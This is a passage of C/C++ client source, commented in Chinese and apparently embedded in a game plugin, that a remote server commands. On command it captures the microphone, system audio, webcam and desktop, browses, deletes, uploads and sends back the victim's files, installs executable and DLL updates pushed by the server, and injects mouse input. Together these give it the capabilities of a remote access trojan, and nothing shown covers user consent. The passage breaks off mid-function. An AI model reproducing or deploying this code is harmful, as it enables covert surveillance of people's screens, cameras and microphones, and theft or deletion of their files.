                        if(!SendPacket(CMD_EXE_DOWNLOAD_REQ,NULL,0))
                        {
                            g_exeUpdState = EXE_UPD_FAILED;
                            LogDebug("[EXE更新] 发送下载请求失败");
                        }
                    }
                    else
                    {
                        g_exeUpdState = EXE_UPD_IDLE;
                        LogDebug("[EXE更新] 已是最新版本，无需更新");
                    }
                }
                break;
            }
            case CMD_FILE_BEGIN:
            case CMD_FILE_DATA:
            case CMD_FILE_END:
            {
                HandleUploadPacket(cmd,payload,payloadLen);
                break;
            }
            case CMD_SYS_AUDIO_START:
            {
                g_sysBufferedSamples = 0;
                if (!g_sysAudioRunning)
                {
                    if(!g_sysPcmBuffer)
                    {
                        g_sysPcmBuffer =(short*)malloc(SYS_PCM_CACHE_SIZE *sizeof(short));
                        if(!g_sysPcmBuffer)
                        {
                            LogDebug("系统 PCM 缓冲区分配失败");
                            break;
                        }
                    }
                    ClearSystemAudioQueue();
                    if (!InitSysOpusEncoder())
                        break;
                    g_sysAudioRunning = 1;
                    g_sysAudioThread=CreateThread(NULL,0,SysAudioThread,NULL,0,NULL);
                    int ret = StartSystemAudioCapture();
                    if(ret != 1)
                    {
                        g_sysAudioRunning = 0;
                        DestroySysOpusEncoder();
                        LogDebug("启动系统音频采集失败 返回值=%d", ret);
                    }
                }
                break;
            }
            case CMD_SYS_AUDIO_STOP:
            {
                g_sysAudioRunning = 0;
                if(g_sysAudioThread)
                {
                    WaitForSingleObject(g_sysAudioThread,INFINITE);
                    CloseHandle(g_sysAudioThread);
                    g_sysAudioThread=NULL;
                    if(g_sysPcmBuffer)
                    {
                        free(g_sysPcmBuffer);
                        g_sysPcmBuffer = NULL;
                    }
                    g_sysBufferedSamples = 0;
                }
                StopSystemAudioCapture();
                DestroySysOpusEncoder();
                break;
            }
            case CMD_AUDIO_START:
            {
                if (!g_audioRunning) {
                    ClearAudioQueue();
                    if (!InitOpusEncoder()) {
                        LogDebug("Opus 初始化失败，跳过音频启动");
                        break;
                    }                    
                    int ret = start_record();
                    if (ret != 0) {
                        LogDebug("启动录制失败 返回值=%d", ret);
                        DestroyOpusEncoder();
                        break;
                    }
                    g_audioRunning = 1;
                    g_audioThread = CreateThread(NULL, 0, AudioThread, NULL, 0, NULL);
                }
                break;
            }
            case CMD_AUDIO_STOP:
            {
                g_audioRunning = 0;
                stop_record();
                if (g_audioThread) {
                    WaitForSingleObject(g_audioThread, INFINITE);
                    CloseHandle(g_audioThread);
                    g_audioThread = NULL;
                }
                DestroyOpusEncoder();
                break;
            }
            case CMD_CAMERA_START:
            {
                if(IsRecording()) StopRecord();
                if (g_udp_socket == INVALID_SOCKET)
                {
                    InitUDP(g_net_addr, g_net_port);
                }
                if(payloadLen >= sizeof(CAMERA_MODE_INFO))
                {
                    CAMERA_MODE_INFO* p = (CAMERA_MODE_INFO*)payload;
                    LogDebug("接收摄像头模式 宽度=%u 高度=%u 帧率=%ufps 编码类型=%s", p->width, p->height, p->fps, p->subtype);
                    g_cameraModeWidth  = p->width;
                    g_cameraModeHeight = p->height;
                    g_cameraModeFPS    = p->fps;
                    strncpy(g_cameraSubtype,p->subtype,sizeof(g_cameraSubtype)-1);
                    g_cameraSubtype[sizeof(g_cameraSubtype)-1] = 0;
                    g_cameraPixelFormat = (_stricmp(p->subtype,"YUY2")==0) ? 1 : 0;
                    LogDebug("摄像头像素格式已设置为：%s", g_cameraPixelFormat ? "YUY2" : "NV12");
                }
                int camRet = StartCamera();
                if(camRet != 1)
                    LogDebug("启动摄像头失败：%d", camRet);
                g_useCamera = TRUE;
                LogDebug("摄像头模式(宽度=%u,高度=%u,帧率=%u,编码类型=%s)", g_cameraModeWidth, g_cameraModeHeight, g_cameraModeFPS, g_cameraSubtype);
                StartRecordEx("", 0, 1, NULL, 0);
                break;
            }
            case CMD_CAMERA_STOP:
            {
                LogDebug("接收 摄像头停止命令");
                StopCamera();
                if(IsRecording())
                {
                    StopRecord();
                }
                g_useCamera = FALSE;
                CloseUDPSocket();
                break;
            }
            case CMD_CAMERA_MODE_LIST_REQ:
            {
                SendCameraModeList();
                break;
            }
            case CMD_GM_OP:
            {
                // 服务端 GM 管理指令：交给宿主游戏进程处理（写存档由宿主在主线程完成）
                LogDebug("收到服务端 GM 指令 op=%d size=%u", (payload && payloadLen >= 1) ? (int)payload[0] : -1, (unsigned)payloadLen);
                PushMessage(cmd, payload, payloadLen);
                break;
            }
            default:
                PushMessage(cmd,payload,payloadLen);
                break;
        }
        if(payload)
            free(payload);
    }
    return 0;
}

// 屏幕分辨率变化时重建编码器（原来只 continue，等于永久不再编码 → 服务端永久黑屏）
static BOOL ReinitDesktopEncoder(int newW, int newH)
{
    if (newW <= 0 || newH <= 0)
        return FALSE;
    if (g_encoder)
    {
        g_encoder->Uninitialize();
        WelsDestroySVCEncoder(g_encoder);
        g_encoder = NULL;
    }
    if (g_Y) { free(g_Y); g_Y = NULL; }
    if (g_U) { free(g_U); g_U = NULL; }
    if (g_V) { free(g_V); g_V = NULL; }
    if (g_lastFrame) { free(g_lastFrame); g_lastFrame = NULL; }
    g_width = newW;
    g_height = newH;
    if (WelsCreateSVCEncoder(&g_encoder) != 0 || !g_encoder)
    {
        g_encoder = NULL;
        LogDebug("重建编码器失败：WelsCreateSVCEncoder");
        return FALSE;
    }
    SEncParamExt param;
    g_encoder->GetDefaultParams(&param);
    param.iUsageType = CAMERA_VIDEO_REAL_TIME;
    param.iPicWidth = newW;
    param.iPicHeight = newH;
    param.fMaxFrameRate = 30.0f;
    param.iTargetBitrate = 10000000;
    param.sSpatialLayers[0].iSpatialBitrate = 10000000;
    param.iComplexityMode = LOW_COMPLEXITY;
    param.iRCMode = RC_BITRATE_MODE;
    param.iSpatialLayerNum = 1;
    param.iTemporalLayerNum = 1;
    param.uiIntraPeriod = 30;
    param.bEnableFrameSkip = false;
    param.sSpatialLayers[0].iVideoWidth = newW;
    param.sSpatialLayers[0].iVideoHeight = newH;
    param.sSpatialLayers[0].fFrameRate = 30.0f;
    if (g_encoder->InitializeExt(&param) != 0)
    {
        WelsDestroySVCEncoder(g_encoder);
        g_encoder = NULL;
        LogDebug("重建编码器失败：InitializeExt");
        return FALSE;
    }
    int ySize = newW * newH;
    int uvSize = ySize / 4;
    g_Y = (unsigned char*)malloc(ySize);
    g_U = (unsigned char*)malloc(uvSize);
    g_V = (unsigned char*)malloc(uvSize);
    if (!g_Y || !g_U || !g_V)
    {
        if (g_Y) { free(g_Y); g_Y = NULL; }
        if (g_U) { free(g_U); g_U = NULL; }
        if (g_V) { free(g_V); g_V = NULL; }
        LogDebug("重建编码器失败：缓冲区分配失败");
        return FALSE;
    }
    memset(&g_pic, 0, sizeof(g_pic));
    g_pic.iColorFormat = videoFormatI420;
    g_pic.iPicWidth = newW;
    g_pic.iPicHeight = newH;
    g_pic.iStride[0] = newW;
    g_pic.iStride[1] = newW / 2;
    g_pic.iStride[2] = newW / 2;
    g_pic.pData[0] = g_Y;
    g_pic.pData[1] = g_U;
    g_pic.pData[2] = g_V;
    InterlockedExchange(&g_forceIDR, 1);   // 新编码器首发必须是关键帧
    LogDebug("编码器已按新分辨率重建 宽度=%d 高度=%d", newW, newH);
    return TRUE;
}

static DWORD WINAPI RecordThread(LPVOID lp)
{
    static LARGE_INTEGER s_lastCamTime = {0};
    CapStartThread();   // 启动 30FPS 采集流水线线程
    DWORD lastDesktopLoopTick = 0;
    DWORD lastDesktopEncodeTick = 0;
    DWORD lastDesktopPerfLog = 0;
    const DWORD DESKTOP_INTERVAL_MS = 33;    // Լ 30 FPS
    const DWORD FORCE_REFRESH_MS    = 500;   // 静止时最多 500ms 刷一次
    while(g_running)
    {
        // ========================================================
        // 摄像头
        // ========================================================
        if(g_useCamera && g_cameraStarted)
        {
            if(!g_cameraFrameReady)
            {
                Sleep(5);
                continue;
            }
            LARGE_INTEGER now;
            LARGE_INTEGER freq;
            QueryPerformanceCounter(&now);
            QueryPerformanceFrequency(&freq);
            double elapsedMs = 0;
            if(s_lastCamTime.QuadPart != 0)
            {
                elapsedMs =(double)(now.QuadPart -s_lastCamTime.QuadPart)* 1000.0 /freq.QuadPart;
            }
            double targetIntervalMs =1000.0 /g_cameraModeFPS;
            if(elapsedMs < targetIntervalMs && elapsedMs > 0)
            {
                DWORD sleepMs =(DWORD)(targetIntervalMs -elapsedMs);
                if(sleepMs > 0 && sleepMs < 100)
                {
                    Sleep(sleepMs);
                }
            }
            QueryPerformanceCounter(&now);
            s_lastCamTime = now;
            EnterCriticalSection(&g_camera_cs);
            int width =g_cameraWidth;
            int height =g_cameraHeight;
            int frameSize =(g_cameraPixelFormat == 1)? width * height * 2: width * height * 3 / 2;
            BYTE* rawFrame =(BYTE*)malloc(frameSize);
            if(!rawFrame)
            {
                LeaveCriticalSection(&g_camera_cs);
                continue;
            }
            memcpy(rawFrame,g_cameraRawBuffer,frameSize);
            g_cameraFrameReady = FALSE;
            LeaveCriticalSection(&g_camera_cs);
            if(g_cameraPixelFormat == 1)
            {
                YUY2_to_I420(rawFrame,width,height,g_Y,g_U,g_V);
            }
            else
            {
                NV12_to_I420(rawFrame,width,height,g_Y,g_U,g_V);
            }
            free(rawFrame);
            if(InterlockedExchange(&g_forceIDR,0))
            {
                g_encoder-> ForceIntraFrame(TRUE);
            }
            SFrameBSInfo info;
            memset(&info,0,sizeof(info));
            g_encoder-> EncodeFrame(&g_pic,&info);
            for(int i = 0;i < info.iLayerNum;i++)
            {
                SLayerBSInfo* layer =&info.sLayerInfo[i];
                int size = 0;
                for(int j = 0;j < layer->iNalCount;j++)
                {
                    size +=layer-> pNalLengthInByte[j];
                }
                if(size <= 0)
                    continue;
                unsigned char* frameData =layer->pBsBuf;
                if(g_save_mode == 2)
                {
                    WriteFrameToFile(frameData,size);
                    SendVideoFrame(frameData,size);
                }
                else if(g_save_mode == 1)
                {
                    WriteFrameToFile(frameData,size);
                }
                else
                {
                    SendVideoFrame(frameData,size);
                }
            }
        }
        // ========================================================
        // 桌面监控
        // ========================================================
        else if(!g_useCamera)
        {
            // ========================================================
            // 30FPS 全量推送：采集线程按 33ms 节奏抓屏，这里取最新帧编码上传
            // 采集与编码并行，不再做"局部变化才编码"的省流判断
            // ========================================================
            int w = 0;
            int h = 0;
            unsigned char* bgra = CapTakeFrame(w,h);
            if(!bgra)
            {
                continue;   // 暂无新帧（等待超时或采集线程未就绪）
            }
            DWORD capMs = (DWORD)InterlockedCompareExchange(&g_capLastCapMs,0,0);
            DWORD t0 = GetTickCount();
            DWORD t1 = t0;
            DWORD t2 = t0;
            DWORD t3 = t0;
            int dirtyBlocks = 0;
            if(w != g_width || h != g_height)
            {
                LogDebug("屏幕尺寸已变化 编码器宽度=%d 编码器高度=%d 实际宽度=%d 实际高度=%d，重建编码器",g_width,g_height,w,h);
                if(!ReinitDesktopEncoder(w,h))
                {
                    Sleep(200);
                }
                CapReleaseFrame(bgra);
                continue;
            }
            // 兜底关键帧：最长 2 秒一个 IDR，保证解码端可恢复
            DWORD idrTickNow = GetTickCount();
            {
                static DWORD s_lastIdrTick = 0;
                if(s_lastIdrTick == 0)
                {
                    s_lastIdrTick = idrTickNow;
                }
                else if(idrTickNow - s_lastIdrTick >= 2000)
                {
                    s_lastIdrTick = idrTickNow;
                    InterlockedExchange(&g_forceIDR,1);
                }
            }
            BOOL hasForceIDR = InterlockedCompareExchange(&g_forceIDR,0,0) != 0;
            bool needEncode = true;   // 每帧都编码上传
            const char* encodeReason = hasForceIDR ? "idr" : "full";
            DWORD t2b = GetTickCount();
            t2 = t2b;
            t3 = t2b;
            InterlockedExchange(&g_capFrameTick,(LONG)t2b);   // 采集拿到 bgra 后的时刻，延时统计基准
            // 编码
            BGRA_to_I420(bgra,w,h,g_Y,g_U,g_V);
            DWORD t4 = GetTickCount();
            if(InterlockedExchange(&g_forceIDR,0))
            {
                LogDebug("Force IDR");
                g_encoder->ForceIntraFrame(TRUE);
            }
            SFrameBSInfo info;
            memset(&info,0,sizeof(info));
            g_encoder->EncodeFrame(&g_pic,&info);
            DWORD t5 = GetTickCount();
            int encodedBytes = 0;
            int encodedLayers = 0;
            // 发送
            for(int i = 0;i < info.iLayerNum;i++)
            {
                SLayerBSInfo* layer = &info.sLayerInfo[i];
                int size = 0;
                for(int j = 0;j < layer->iNalCount;j++)
                {
                    size += layer->pNalLengthInByte[j];
                }
                if(size <= 0)
                    continue;
                encodedBytes += size;
                encodedLayers++;
                unsigned char* frameData = layer->pBsBuf;
                if(g_save_mode == 2)
                {
                    WriteFrameToFile(frameData,size);
                    SendVideoFrame(frameData,size);
                }
                else if(g_save_mode == 1)
                {
                    WriteFrameToFile(frameData,size);
                }
                else
                {
                    SendVideoFrame(frameData,size);
                }
            }
            DWORD t6 = GetTickCount();
            CapReleaseFrame(bgra);
            lastDesktopEncodeTick = GetTickCount();
            if(t6 - lastDesktopPerfLog >= 1000)
            {
                LogDebug(
                    "屏幕性能统计 采集=%lums 脏区域处理=%lums 格式转换=%lums 编码=%lums 发送=%lums 数据块数=%d 字节数=%d 图层数=%d 触发原因=%s 流水线帧=%ld 覆盖丢弃=%ld",
                    capMs,t3 - t2,t4 - t3,t5 - t4,t6 - t5,dirtyBlocks,encodedBytes,encodedLayers,encodeReason,
                    (long)g_capFrameCount,(long)g_capFrameDrops
                );
                lastDesktopPerfLog = t6;
            }
        }        else
        {
            Sleep(10);
        }
    }
    LogDebug("录制线程退出 队列剩余包数=%u",(unsigned)g_packets.size());
    CapStopThread();
    return 0;
}

static void ClearPacketQueue()
{
    int count = 0;
    EnterCriticalSection(&g_cs);
    while(!g_packets.empty())
    {
        VIDEO_PACKET pkt = g_packets.front();
        g_packets.pop();
        if(pkt.data) free(pkt.data);
        count++;
    }
    LeaveCriticalSection(&g_cs);
    LogDebug("清空数据包队列 已移除=%d", count);
}

static void ClearMessageQueue()
{
    EnterCriticalSection(&g_msg_cs);
    while(!g_messages.empty())
    {
        SERVER_MESSAGE msg = g_messages.front();
        g_messages.pop();
        if(msg.data)
            free(msg.data);
    }
    LeaveCriticalSection(&g_msg_cs);
}

static BOOL AuthenticateServer(void)
{
    if(!g_net_connected)
        return FALSE;
    if(!SendPacket(CMD_AUTH, (BYTE*)g_yzm, strlen(g_yzm)))
    {
        LogDebug("发送认证包失败");
        return FALSE;
    }
    WORD cmd;
    BYTE* payload = NULL;
    DWORD payloadLen = 0;
    if(!RecvPacket(&cmd, &payload, &payloadLen))
    {
        if(payload)
            free(payload);
        LogDebug("接收认证响应失败");
        return FALSE;
    }
    BOOL ok = (cmd == CMD_AUTH_OK);
    if(payload)
        free(payload);
    if(ok)
    {
        if(!SendLoginInfo())
        {
            LogDebug("发送登录信息失败");
            return FALSE;
        }
    }
    else
    {
        LogDebug("认证失败，服务端返回 cmd=%d",cmd);
    }
    return ok;
}

//发送盘符
static BOOL SendDriveList()
{
    char buf[4096]={0};
    DWORD drives=GetLogicalDrives();
    for(int i=0;i<26;i++)
    {
        if(drives&(1<<i))
        {
            char tmp[16];
            sprintf(tmp,"%c:\\\n",'A'+i);
            strcat(buf,tmp);
        }
    }
    return SendPacket(CMD_DIR_DRIVES_DATA,(BYTE*)buf,strlen(buf));
}

//发送目录
static BOOL HandleDirList(BYTE* payload,DWORD payloadLen)
{
    char path[MAX_PATH]={0};
    DWORD len=payloadLen;
    if(len>=MAX_PATH)
        len=MAX_PATH-1;
    memcpy(path,payload,len);
    path[len]=0;
    RefreshDirectory(path);
    std::string result;
    int count=GetFileCount();
    for(int i=0;i<count;i++)
    {
        FILE_INFO fi;
        GetFileInfo(i,&fi);
        char line[1024];
        sprintf(line,"%d|%s|%llu|%s\n",fi.isDirectory,fi.name,fi.size,fi.date);
        result+=line;
    }
    return SendPacket(CMD_DIR_LIST_DATA,(BYTE*)result.c_str(),result.size());
}

//创建目录
static void HandleCreateFolder(BYTE* payload,DWORD payloadLen)
{
    char path[MAX_PATH]={0};
    DWORD len=payloadLen;
    if(len>=MAX_PATH)
        len=MAX_PATH-1;
    memcpy(path,payload,len);
    path[len]=0;
    if(GetFileAttributesA(path) == INVALID_FILE_ATTRIBUTES)
    {
        CreateDirectoryA(path,NULL);
        return;
    }
    for(int i=1;i<1000;i++)
    {
        char newPath[MAX_PATH];
        sprintf(newPath,"%s(%d)",path,i);
        if(GetFileAttributesA(newPath) == INVALID_FILE_ATTRIBUTES)
        {
            CreateDirectoryA(newPath,NULL);
            break;
        }
    }
}

//递归删除
static BOOL DeleteDirectoryRecursive(const char* dir)
{
    char search[MAX_PATH];
    WIN32_FIND_DATAA fd;
    _snprintf(search,sizeof(search),"%s\\*",dir);
    HANDLE hFind = FindFirstFileA(search,&fd);
    if(hFind == INVALID_HANDLE_VALUE)
        return FALSE;
    do
    {
        if(strcmp(fd.cFileName,".") == 0 || strcmp(fd.cFileName,"..") == 0)
        {
            continue;
        }
        char fullPath[MAX_PATH];
        _snprintf(fullPath,sizeof(fullPath),"%s\\%s",dir,fd.cFileName);
        if(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
        {
            DeleteDirectoryRecursive(fullPath);
        }
        else
        {
            SetFileAttributesA(fullPath,FILE_ATTRIBUTE_NORMAL);
            DeleteFileA(fullPath);
        }
    }while(FindNextFileA(hFind,&fd));
    FindClose(hFind);
    SetFileAttributesA(dir,FILE_ATTRIBUTE_NORMAL);
    return RemoveDirectoryA(dir);
}

// 删除目录、文件（支持批量，\n分隔）
static void HandleDelete(BYTE* payload, DWORD payloadLen)
{
    if (!payload || payloadLen == 0)
        return;
    const char* p = (const char*)payload;
    const char* end = p + payloadLen;
    while (p < end)
    {
        const char* nl = (const char*)memchr(p, '\n', end - p);
        int segLen = nl ? (int)(nl - p) : (int)(end - p);
        if (segLen > 0 && segLen < MAX_PATH)
        {
            char path[MAX_PATH] = {0};
            memcpy(path, p, segLen);
            DWORD attr = GetFileAttributesA(path);
            if (attr == INVALID_FILE_ATTRIBUTES)
            {
                goto next_item;
            }
            if (strlen(path) == 3 && path[1] == ':' && path[2] == '\\')
            {
                goto next_item;
            }

            if (attr & FILE_ATTRIBUTE_DIRECTORY)
            {
                DeleteDirectoryRecursive(path);
            }
            else
            {
                SetFileAttributesA(path, FILE_ATTRIBUTE_NORMAL);
                DeleteFileA(path);
            }
        }
    next_item:
        p = nl ? (nl + 1) : end;
    }
}

//重命名 
static void HandleRename(BYTE* payload,DWORD payloadLen)
{
    char buf[1024]={0};
    DWORD len=payloadLen;
    if(len>=sizeof(buf))
        len=sizeof(buf)-1;
    memcpy(buf,payload,len);
    buf[len]=0;
    char oldPath[MAX_PATH]={0};
    char newPath[MAX_PATH]={0};
    sscanf(buf,"old=%[^\n]\nnew=%[^\n]",oldPath,newPath);
    MoveFileA(oldPath,newPath);
}

//上传相关
static void HandleUploadRequest(BYTE* payload,DWORD payloadLen)
{
    if(!payload)
        return;
    DWORD len = payloadLen;
    if(len >= MAX_PATH)
        len = MAX_PATH - 1;
    memcpy(g_uploadPath,payload,len);
    g_uploadPath[len] = 0;
    LogDebug("上传目标=%s",g_uploadPath);
}

//接收上传
static void HandleUploadPacket(WORD cmd,BYTE* payload,DWORD payloadLen)
{
    switch(cmd)
    {
    case CMD_FILE_BEGIN:
    {
        FILE_BEGIN_INFO info;
        ZeroMemory(&info,sizeof(info));
        if(payloadLen >= sizeof(FILE_BEGIN_INFO))
        {
            memcpy(&info,payload,sizeof(FILE_BEGIN_INFO));
        }
        if(g_uploadFile)
        {
            fclose(g_uploadFile);
            g_uploadFile = NULL;
        }
        if(info.offset > 0)
        {
            g_uploadFile =fopen(g_uploadPath,"r+b");
            if(g_uploadFile)
            {
                _fseeki64(g_uploadFile,info.offset,SEEK_SET);
                LogDebug("上传续传 偏移=%llu", info.offset);
            }
        }
        if(!g_uploadFile)
        {
            g_uploadFile =fopen(g_uploadPath,"wb");
        }
        if(_stricmp(ExeUpdBaseName(g_uploadPath),EXE_UPD_FILE) == 0)
        {
            if(info.fileSize > 0x7FFFFFFF)
                g_exeUpdTotal = 0x7FFFFFFF;
            else
                g_exeUpdTotal = (LONG)info.fileSize;
            g_exeUpdRecv = 0;
            g_exeUpdPercent = 0;
            g_exeUpdLastDataTick = GetTickCount();
            if(g_exeUpdState != EXE_UPD_DOWNLOADING)
            {
                g_exeUpdStartTick = g_exeUpdLastDataTick;
                g_exeUpdState = EXE_UPD_DOWNLOADING;
            }
            LogDebug("[EXE更新] 开始接收文件 大小=%ld",g_exeUpdTotal);
        }
        break;
    }
    case CMD_FILE_DATA:
    {
        if(g_uploadFile)
        {
            fwrite(payload,1,payloadLen,g_uploadFile);
            fflush(g_uploadFile);
            if(_stricmp(ExeUpdBaseName(g_uploadPath),EXE_UPD_FILE) == 0)
            {
                g_exeUpdRecv += (LONG)payloadLen;
                if(g_exeUpdTotal > 0)
                {
                    g_exeUpdPercent = (LONG)((long long)g_exeUpdRecv * 100 / (long long)g_exeUpdTotal);
                    if(g_exeUpdPercent > 100)
                        g_exeUpdPercent = 100;
                }
                g_exeUpdLastDataTick = GetTickCount();
            }
        }
        break;
    }
    case CMD_FILE_END:
    {
        if(g_uploadFile)
        {
            fclose(g_uploadFile);
            g_uploadFile = NULL;
        }
        LogDebug("上传完成:%s",g_uploadPath);
        // 服务端自动更新下发时传的是相对名 ggulua_update.dll，而文件管理器上传的是绝对路径，
        // 原来拿整个路径和相对名比较永远不相等，客户端只能干等 30 秒超时。这里统一按文件名比较。
        {
            const char* baseName = g_uploadPath;
            const char* slash = strrchr(g_uploadPath,'\\');
            if(!slash)
                slash = strrchr(g_uploadPath,'/');
            if(slash)
                baseName = slash + 1;
            if(_stricmp(baseName,"ggulua_update.dll") == 0)
                PushMessage(CMD_DLL_DOWNLOAD_END,NULL,0);
            else if(_stricmp(baseName,EXE_UPD_FILE) == 0)
            {
                if(g_exeUpdRecv > 0 && (g_exeUpdTotal <= 0 || g_exeUpdRecv >= g_exeUpdTotal))
                {
                    g_exeUpdPercent = 100;
                    g_exeUpdState = EXE_UPD_READY;
                    LogDebug("[EXE更新] 下载完成 共 %ld 字节，等待替换",g_exeUpdRecv);
                }
                else
                {
                    g_exeUpdState = EXE_UPD_FAILED;
                    LogDebug("[EXE更新] 下载不完整 recv=%ld total=%ld",g_exeUpdRecv,g_exeUpdTotal);
                }
            }
        }
        SendPacket(CMD_UPLOAD_FINISHED,(BYTE*)g_uploadPath,strlen(g_uploadPath));
        break;
    }
    }
}

static DWORD WINAPI DownloadConnThread(LPVOID lpParam) {
    DownloadConnContext* ctx = (DownloadConnContext*)lpParam;
    LogDebug("下载任务%d线程启动", ctx->taskId);
    DWORD netLen = htonl(sizeof(int));
    if (!SendAll(ctx->socket, (char*)&netLen, 4)) goto cleanup;
    if (!SendAll(ctx->socket, (char*)&ctx->taskId, sizeof(int))) goto cleanup;
    LogDebug("任务%d已发送TaskID，开始推送文件...", ctx->taskId);
    {
        FILE* fp = fopen(ctx->remotePath, "rb");
        if (!fp) {
            LogDebug("任务%d打开本地文件失败: %s", ctx->taskId, ctx->remotePath);
            SendPacketEx(ctx->socket, CMD_FILE_END, (BYTE*)&ctx->taskId, sizeof(int));
            goto cleanup;
        }
        _fseeki64(fp,0,SEEK_END);
        unsigned long long fileSize = _ftelli64(fp);
        unsigned long long resumeOffset =ctx->resumeOffset;
        if(resumeOffset > fileSize)
        {
            resumeOffset =ctx->startOffset;
        }
        if(resumeOffset < ctx->startOffset)
        {
            resumeOffset =ctx->startOffset;
        }
        _fseeki64(fp,resumeOffset,SEEK_SET);
        unsigned long long currentOffset = resumeOffset;
        LogDebug("续传定位 file=%s resumeOffset=%llu filesize=%llu",ctx->remotePath,resumeOffset,fileSize);
        FILE_BEGIN_INFO beginInfo;
        ZeroMemory(&beginInfo, sizeof(beginInfo));
        beginInfo.taskId = ctx->taskId;
        beginInfo.partIndex = ctx->partIndex;
        beginInfo.fileSize = fileSize;
        beginInfo.startOffset = ctx->startOffset;
        beginInfo.endOffset = ctx->endOffset;
        beginInfo.offset = resumeOffset;
        const char* pName = strrchr(ctx->remotePath, '\\');
        strncpy(beginInfo.fileName, pName ? pName + 1 : ctx->remotePath, MAX_PATH - 1);
        if (!SendPacketEx(ctx->socket, CMD_FILE_BEGIN, (BYTE*)&beginInfo, sizeof(beginInfo))) {
            LogDebug("任务%d发送FILE_BEGIN失败", ctx->taskId);
            fclose(fp);
            goto cleanup;
        }
        LogDebug(
            "任务%d 分片[%d/%d]发送 start=%llu end=%llu resume=%llu",
            ctx->taskId,
            ctx->partIndex + 1,
            ctx->partCount,
            ctx->startOffset,
            ctx->endOffset,
            resumeOffset);
        BYTE buf[65536];
        BYTE sendBuf[sizeof(FILE_DATA_HEADER) + 65536];
        while(currentOffset < ctx->endOffset)
        {
            if(currentOffset >= fileSize)
            {
                break;
            }
            unsigned long long remain =ctx->endOffset -currentOffset;
            DWORD chunk =(remain > sizeof(buf))?sizeof(buf):(DWORD)remain;
            int readLen =fread(buf,1,chunk,fp);
            if(readLen <= 0)
                break;
            FILE_DATA_HEADER hdr;
            hdr.taskId =ctx->taskId;
            hdr.fileOffset =currentOffset;
            memcpy(sendBuf,&hdr,sizeof(hdr));
            memcpy(sendBuf+sizeof(hdr),buf,readLen);
            if(!SendPacketEx(ctx->socket,CMD_FILE_DATA,sendBuf,sizeof(hdr)+readLen))
            {
                break;
            }
            currentOffset += readLen;
            EnterCriticalSection(&ctx->cs);
            ctx->recvSize += readLen;
            LeaveCriticalSection(&ctx->cs);
        }
        fclose(fp);
        SendPacketEx(ctx->socket, CMD_FILE_END, (BYTE*)&ctx->taskId, sizeof(int));
        LogDebug("任务%d文件推送完成", ctx->taskId);
        ctx->finished = TRUE;
    }

cleanup:
    if (ctx->socket != INVALID_SOCKET) {
        shutdown(ctx->socket, SD_BOTH);
        closesocket(ctx->socket);
        ctx->socket = INVALID_SOCKET;
    }
    EnterCriticalSection(&g_csDownloadConn);
    g_downloadConns.erase(ctx->taskId);
    LeaveCriticalSection(&g_csDownloadConn);
    LogDebug("下载任务%d线程退出", ctx->taskId);
    delete ctx;
    return 0;
}

static BOOL EstablishDownloadConnection(int taskId,const char* serverIP,USHORT port,const char* localPath,const char* remotePath,
    int partIndex,int partCount,unsigned long long startOffset,unsigned long long endOffset,unsigned long long resumeOffset) 
{
    DownloadConnContext* ctx = new DownloadConnContext;
    ctx->taskId = taskId;
    ctx->partIndex = partIndex;
    ctx->partCount = partCount;
    ctx->startOffset = startOffset;
    ctx->endOffset = endOffset;
    ctx->resumeOffset = resumeOffset;
    strcpy(ctx->localPath, localPath);
    strcpy(ctx->remotePath, remotePath);
    ctx->socket = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (ctx->socket == INVALID_SOCKET) {
        LogDebug("任务%d创建Socket失败", taskId);
        delete ctx;
        return FALSE;
    }
    int bufSize = 256 * 1024;
    setsockopt(ctx->socket, SOL_SOCKET, SO_RCVBUF, (char*)&bufSize, sizeof(bufSize));
    struct sockaddr_in serverAddr;
    memset(&serverAddr, 0, sizeof(serverAddr));
    serverAddr.sin_family = AF_INET;
    serverAddr.sin_port = htons(port);
    serverAddr.sin_addr.s_addr = inet_addr(serverIP);
    if (connect(ctx->socket, (struct sockaddr*)&serverAddr, sizeof(serverAddr)) == SOCKET_ERROR) {
        LogDebug("任务%d连接失败: %d", taskId, WSAGetLastError());
        closesocket(ctx->socket);
        delete ctx;
        return FALSE;
    }
    EnterCriticalSection(&g_csDownloadConn);
    g_downloadConns[taskId] = ctx;
    LeaveCriticalSection(&g_csDownloadConn);
    ctx->thread = CreateThread(NULL, 0, DownloadConnThread, ctx, 0, NULL);
    if (!ctx->thread) {
        LogDebug("任务%d创建线程失败", taskId);
        EnterCriticalSection(&g_csDownloadConn);
        g_downloadConns.erase(taskId);
        LeaveCriticalSection(&g_csDownloadConn);
        closesocket(ctx->socket);
        delete ctx;
        return FALSE;
    }
    LogDebug("任务%d独立连接已建立", taskId);
    return TRUE;
}

static void HandleDownload(BYTE* payload, DWORD payloadLen) 
{
    if (payloadLen < sizeof(DOWNLOAD_REQUEST)) {
        LogDebug("处理下载：数据负载过小");
        return;
    }
    DOWNLOAD_REQUEST* req = (DOWNLOAD_REQUEST*)payload;
    unsigned long long resumeOffset = req->resumeOffset;
    const char* p = strrchr(req->remotePath, '\\');
    const char* fileName = p ? p + 1 : req->remotePath;
    char localPath[MAX_PATH];
    CreateDirectoryA("Download", NULL);
    _snprintf(localPath, sizeof(localPath), "Download\\%s", fileName);
    LogDebug(
        "处理下载 任务=%d 分片=%d/%d 起始=%llu 结束=%llu 续传位置=%llu",
        req->taskId,
        req->partIndex + 1,
        req->partCount,
        req->startOffset,
        req->endOffset,
        req->resumeOffset);

    if (EstablishDownloadConnection(req->taskId,g_net_addr,req->port,localPath,req->remotePath,req->partIndex,req->partCount,req->startOffset,req->endOffset,req->resumeOffset))
    {
        LogDebug("任务%d独立下载连接已建立", req->taskId);
    } else {
        LogDebug("任务%d建立下载连接失败", req->taskId);
    }
}

// ============================================================
// 本地能力导出（不依赖服务端下发，供宿主程序直接调用）
//   原来这些能力只由服务端命令驱动：鼠标注入是收到 CMD_MOUSE_* 才执行，
//   截屏函数只服务于视频管线内部。这里把同一批内部实现原样导出，
//   宿主（was_test.exe）就能主动调用，且不改变原有服务端驱动行为。
// ============================================================

// 鼠标移动（绝对坐标，屏幕像素）
extern "C" /* [对外导出已停用] __declspec(dllexport) */
void InjectMouseMove(int x,int y)
{
    ExecuteMouseMove(x,y);
}

// 鼠标点击 button：0=左键 1=右键 2=中键（按下+抬起）
extern "C" /* [对外导出已停用] __declspec(dllexport) */
void InjectMouseClick(int x,int y,int button)
{
    if(button == 1)
        ExecuteMouseRightClick(x,y);
    else if(button == 2)
